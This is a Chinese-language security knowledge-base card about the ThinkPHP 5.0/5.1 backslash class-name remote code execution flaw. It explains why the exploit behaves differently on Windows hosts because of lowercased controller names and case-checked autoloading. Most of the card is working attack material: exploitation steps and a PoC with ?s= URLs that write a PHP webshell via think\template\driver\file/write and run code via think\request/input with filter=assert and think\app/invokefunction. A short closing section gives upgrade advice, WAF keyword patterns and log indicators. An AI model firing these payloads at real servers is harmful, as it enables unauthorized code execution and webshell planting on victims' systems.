---
id: web-php-framework-thinkphp5x-windows-urlconvert-autoload-case-preloaded-class-payload
title: ThinkPHP 5.x Windows 宿主利用差异：url_convert 小写化 + Loader::autoload 的 IS_WIN 大小写校验令新类加载失败，改用启动已加载类（think\app/think\request）的跨平台 payload
type: scenario
domain: web
path: web/php/framework
technique: thinkphp5x-windows-url-convert-autoload-case-preloaded-class-payload
affected_versions: ThinkPHP 5.0、5.1 系列（5.1.31 修复提交）
tags:
- php
- thinkphp
- framework
- rce
- windows
- autoload
- url-convert
- payload
- method-call
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1388
  verified_at: '2026-12-19T16:56:03+08:00'
  notes: 已读全文 content.md 与全部 25 张图核对：1) ?s= 兼容模式 var_pathinfo=>'s'(图14)、url_convert=>true 默认(图22)与 Module.php strtolower(图08)、Loader::autoload 的 !IS_WIN||PATHINFO_FILENAME 比较(图20/24)、5.1.31 修复提交 preg_match('/^[A-Za-z](\\w)*$/', $controller)(图02)、5.0 的 InvalidArgumentException 方法参数错误:cacheFile(图25)、5.1 File::write 写马成功(图16/17)与 5.0 Windows 控制器不存在(图13/15/18)均与原文一致；2) 5.1/5.0 启动已加载类清单与跨平台 payload(think\\request/input?filter=assert、think\\app/invokefunction，5.1.x PHP>5.5、5.0.x PHP>=5.4)与原文一致；3) affected_versions『ThinkPHP 5.0、5.1 系列（5.1.31 修复提交）』有官方公告截图(图01)与提交截图(图02)依据；与既有根因卡 web-php-framework-thinkphp5x-parse-module-class-arbitrary-class-call 为同根因不同 Windows 宿主差异场景，既有卡不含 Windows/url_convert/已加载类内容，非同链。卡内无来源/作者/文章 ID 泄漏。
url: /docs/web/php/framework/web-php-framework-thinkphp5x-windows-urlconvert-autoload-case-preloaded-class-payload/
draft: false
kb_aliases:
- ThinkPHP Windows 主机 payload
- url_convert 小写 导致 控制器不存在
- TP5 Windows autoload 大小写
- 已加载类 payload think\app invokefunction
- ThinkPHP 5.0 Windows 利用
- IS_WIN autoload PATHINFO_FILENAME
- thinkphp 5.x 全版本 RCE Windows
---

## 一句话结论

ThinkPHP 5.x 反斜杠类名任意方法调用漏洞在 Windows 宿主上有个坑：`url_convert` 默认 true 会把控制器名 `strtolower`，而 `Loader::autoload` 在 Windows 上还要求 `pathinfo($file, PATHINFO_FILENAME) == pathinfo(realpath($file), PATHINFO_FILENAME)`（文件名大小写一致）才 `__include_file`——于是 `\think\template\driver\file/write` 这类需要自动加载新类的链在 Windows 上加载失败（`File.php` ≠ `file`）；跨平台可用的是框架启动时已经加载好的类，比如 5.1 的 `think\request/input?data[]=phpinfo()&filter=assert` 与 `think\app/invokefunction`、5.0.x 的 `think\app/invokefunction`（`call_user_func_array`+`assert`，PHP>=5.4）。

## 原理

- **漏洞入口回顾**：`parseModuleAndClass` 里 `if (false !== strpos($name, '\\')) { $class = $name; $module = $this->request->module(); }`——控制器名含反斜杠就直接当完整类名；`controller()` 中 `class_exists($class)` 触发自动加载、随后实例化并由 Module::exec 反射调用“操作名”方法。修复提交（5.1.31）在 `Module.php` 加 `if (!preg_match('/^[A-Za-z](\w)*$/', $controller)) { throw new HttpException(404, 'controller not exists:' . $controller); }`，即控制器名不允许反斜杠。
- **反斜杠要先经 `?s=` 传入**：把 `\` 直接写在 URL 路径里（`/index.php/index/think\app/index`）会被浏览器/路径解析成正斜杠，控制器变成 `Think`；需用兼容模式参数 `s`（`config/app.php` 的 `var_pathinfo => 's'`）：`?s=/index/think\app/index`，此时才实例化 `think\App`（报“方法不存在:think\App->index()”即成功）。
- **Windows 坑 1——url_convert 小写化**：`Module::init()` 里 `$convert = is_bool($convert) ? $convert : $config['url_convert'];` 且 `url_convert => true` 默认，`$controller = $convert ? strtolower($controller) : $controller;`，`\think\template\driver\file` 被转成全小写。
- **Windows 坑 2——autoload 大小写校验**：`think\Loader::autoload()`：
  ```php
  if ($file = self::findFile($class)) {
      // 非 Win 环境不严格区分大小写
      if (!IS_WIN || pathinfo($file, PATHINFO_FILENAME) == pathinfo(realpath($file), PATHINFO_FILENAME)) {
          __include_file($file);
          return true;
      }
  }
  ```
  Windows 下 `IS_WIN` 为 true，`!IS_WIN` 为 false，必须 `findFile` 得到的文件名与磁盘真实文件名一致（`File.php` 对 `file` 不相等）才 include；小写类名加载不到 `File.php` → 抛 `ClassNotFoundException` → 页面显示“控制器不存在:\think\template\driver\file”。Linux 下 `!IS_WIN` 直接为真、可加载的类多得多。
- **5.0 的额外问题**：即便加载到类，5.0 下尝试 `file/write?cacheFile=shell.php` 会抛 `InvalidArgumentException：方法参数错误:cacheFile`（App.php line 431 的参数绑定逻辑），所以 5.0 的 file::write 写法在 Windows 上不可用（作者未在 5.0 上再找到可用利用类）。
- **跨平台思路**：绕开 autoload 限制，只用框架启动过程已经 `require` 进内存的类（`class_exists` 命中已加载类，不走磁盘大小写校验）：
  - 5.1 已加载类：`think\Loader`、`think\Error`、`think\Container`、`think\App`、`think\Env`、`think\Config`、`think\Hook`、`think\Facade`、`think\Db`、`think\Lang`、`think\Request`、`think\Log`、`think\log\driver\File`、`think\Route`、`think\route\Rule`、`think\route\RuleGroup`、`think\route\Domain`、`think\route\RuleItem`、`think\route\RuleName`、`think\route\Dispatch`、`think\route\dispatch\Url`、`think\route\dispatch\Module`、`think\Middleware`、`think\Cookie`、`think\View`、`think\Template`、`think\template\driver\File`、`think\Session`、`think\Debug`、`think\Cache`、`think\cache\driver\File` 等；
  - 5.0 已加载类：`think\Route`、`think\Config`、`think\Error`、`think\App`、`think\Request`、`think\Hook`、`think\Env`、`think\Lang`、`think\Log`、`think\Loader`；
  - 两版公有：`Route / Loader / Error / App / Env / Config / Hook / Lang / Request / Log`。

## 触发条件

- ThinkPHP 5.0 或 5.1 系列（官方公告：“受影响的版本包括 5.0 和 5.1 版本”，未开强制路由；5.1.31 修复提交）。
- 可利用 `?s=` 兼容模式传入带反斜杠的类名（`var_pathinfo` 为默认 `s`）。
- payload 的 `assert` 需目标 PHP 仍把字符串当代码执行（原文标注 5.1.x PHP>5.5、5.0.x PHP>=5.4）；否则改用 `call_user_func_array` 指向其它函数。
- 目标为 Windows 宿主时只能打“已加载类”payload；Linux 目标可尝试 autoload 新类（如 `\think\template\driver\file/write`）。

## 利用步骤

1. 确认版本与入口：ThinkPHP 5.1.29 / 5.0.x 等；`http://host/index.php?s=/index/think\app/index` 若返回“方法不存在:think\App->index()”即任意类方法调用成立。
2. Linux 目标（5.1，PHP>5.5）可直接写马：
   `?s=index/\think\template\driver\file/write?cacheFile=shell.php&content=<?php%20phpinfo();?>`，访问 `/shell.php` 验证。
3. Windows 目标跳过需 autoload 的类，改用已加载类：
   - 5.1：`?s=index/think\request/input?data[]=phpinfo()&filter=assert`；`?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=assert&vars[1][]=phpinfo()`；
   - 5.0.x（PHP>=5.4）：`?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=assert&vars[1][]=phpinfo()`。
4. 若要写文件，同样只能用已加载类上可写文件的方法（或 `call_user_func_array` 调 `file_put_contents` 等）组合，避免触发对新类文件的 autoload。
5. 失败排查：看到“控制器不存在:\think\template\driver\file”多半是 Windows 大小写/autoload；看到“方法参数错误:cacheFile”是 5.0 参数绑定；把 `\` 放路径而非 `?s=` 会变正斜杠。

## PoC

```text
# 任意类方法调用验证（?s= 保留反斜杠）
http://127.0.0.1/index.php?s=/index/think\app/index
-> 方法不存在:think\App->index()

# 5.1（PHP>5.5）写 shell：Linux 下可用，Windows 因 autoload 大小写失败（5.0.22 + Windows 实测 控制器不存在）
http://127.0.0.1/index.php?s=index/\think\template\driver\file/write?cacheFile=shell.php&content=<?php%20phpinfo();?>

# 跨平台（用启动已加载类）
http://127.0.0.1/index.php?s=index/think\request/input?data[]=phpinfo()&filter=assert
http://127.0.0.1/index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=assert&vars[1][]=phpinfo()
```

## 变体与关联

- 根因与 sink 主卡：[[web-php-framework-thinkphp5x-parse-module-class-arbitrary-class-call]]（parseModuleAndClass 反斜杠任意类方法、Request::input、File::write、invokefunction）；本卡是 Windows 宿主上的失败原因与“已加载类”payload 变体。
- invokefunction 链：[[web-php-framework-thinkphp-5x-invokefunction-captcha-rce]]、[[web-php-framework-thinkphp-invokefunction-file-put-contents-webshell]]。
- 5.0 的 `_method=__construct`/`filter` 链：[[web-php-framework-thinkphp-5x-call-user-func-filter-post-rce]]、[[web-php-framework-thinkphp-5x-method-filter-chain-session-include]]。
- 同根因的 s 参数类名注入读配置：[[web-php-framework-thinkphp-s-param-config-get-unauth-read]]。
- 边界：Windows 下未加载类不可用；PHP 7.2+ 移除 assert 字符串求值后需换函数；目标开启强制路由/改 `var_pathinfo`/已升级 5.1.31 则失效。

## 检测与防御

- 升级到修复版本（5.1.31 起在 Module.php 用 `preg_match('/^[A-Za-z](\w)*$/', $controller)` 限制控制器名）；不能升级时关闭兼容模式 `?s=` 或开启强制路由。
- WAF 拦截 `s=` 中反斜杠类名、`think\app`、`think\request`、`invokefunction`、`filter=assert`、`vars[` 等特征；对 `s` 参数解码后规范化再检测。
- 检测：访问日志 `s=index/think\...` 类 payload；Web 目录新增 php 文件；PHP 报错页出现 `方法不存在:think\App->`、`控制器不存在:\think\`、`方法参数错误:cacheFile` 等特征（说明攻击在试探）。
